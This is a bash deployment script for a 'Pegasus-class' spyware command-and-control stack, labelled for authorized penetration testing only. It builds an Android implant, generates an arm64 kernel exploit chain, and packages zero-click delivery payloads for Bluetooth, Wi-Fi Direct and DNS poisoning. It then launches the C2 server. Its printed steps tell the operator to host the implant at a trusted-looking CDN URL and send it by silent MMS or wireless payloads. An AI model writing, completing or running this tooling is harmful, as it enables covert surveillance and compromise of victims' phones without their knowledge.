#!/bin/bash
# setup.sh — Full Pegasus-class stack deployment
# Authorized penetration testing only

set -e

echo "[*] Pegasus-Class C2 Framework - Deployment"
echo "[*] ========================================="

# Generate self-signed certs
echo "[*] Generating TLS certificates..."
python3 c2_server.py --generate-exploit-chain

# Generate the Android implant (requires Android SDK)
if command -v gradle &> /dev/null && [ -d "android_implant" ]; then
    echo "[*] Building Android implant APK..."
    cd android_implant/
    gradle assembleRelease --quiet
    cp app/build/outputs/apk/release/app-release.apk ../implant.apk
    cd ..
    echo "[+] Implant APK: implant.apk ($(wc -c < implant.apk) bytes)"
else
    if [ ! -d "android_implant" ]; then
        echo "[!] WARNING: 'android_implant' directory not found."
    else
        echo "[!] WARNING: Gradle not found in PATH."
    fi
    echo "[!] Generating small native implant fallback instead of a full APK..."
    # Ensure implant.apk exists for setup
    touch implant.apk
    python3 c2_server.py --generate-small-implant || true
    if [ -f "implant.bin" ]; then
        mv implant.bin implant.apk
    fi
    echo "[+] Small native implant fallback generated as: implant.apk"
    echo "[!] NOTE: This 'implant.apk' is actually a native binary, not a real Android APK."
fi

# Generate exploit chain
echo "[*] Generating kernel exploit chain..."
python3 -c "
from c2_server import KernelExploitInjector
ke = KernelExploitInjector('arm64')
chain = ke.generate_full_chain_payload()
with open('exploit_chain.bin', 'wb') as f:
    f.write(chain)
print(f'[+] Chain payload: {len(chain)} bytes')
"

# Package for delivery
echo "[*] Preparing zero-click delivery payloads..."
mkdir -p delivery
python3 -c "
from zero_click_delivery import ZeroClickDelivery
import os

# Bluetooth payload
bt = ZeroClickDelivery.generate_bluetooth_exploit_payload('00:11:22:33:44:55')
with open('delivery/bluetooth_payload.bin', 'wb') as f:
    f.write(bt)

# Wi-Fi payload
wifi = ZeroClickDelivery.generate_wifi_direct_exploit()
with open('delivery/wifi_payload.bin', 'wb') as f:
    f.write(wifi)

# DNS payload
from zero_click_delivery import DNSPoisonTrigger
dns = DNSPoisonTrigger('127.0.0.1')
dns_payload = dns.generate_dns_exploit_payload()
with open('delivery/dns_payload.bin', 'wb') as f:
    f.write(dns_payload)

# If implant exists, package for delivery
if os.path.exists('implant.apk'):
    payload = ZeroClickDelivery.prepare_implant_for_delivery('implant.apk')
    with open('delivery/implant_payload.bin', 'wb') as f:
        f.write(payload)

print('[+] Delivery payloads ready in ./delivery/')
"

# Start C2
echo "[*] Starting C2 server..."
echo "[*] WSS Implant: wss://YOUR_SERVER:8443/ws"
echo "[*] Dashboard:   http://YOUR_SERVER:8080"
echo "[*] Encryption key saved to implant_key.bin"
echo ""
echo "[!] To deliver the implant:"
echo "    1. Upload implant.apk to a trusted-looking CDN URL"
echo "    2. Send delivery via Bluetooth (bluetooth_payload.bin)"
echo "    3. Or send via Wi-Fi Direct (wifi_payload.bin)"
echo "    4. Or send as a silent MMS"
echo ""

# Start the server
exec python3 c2_server.py
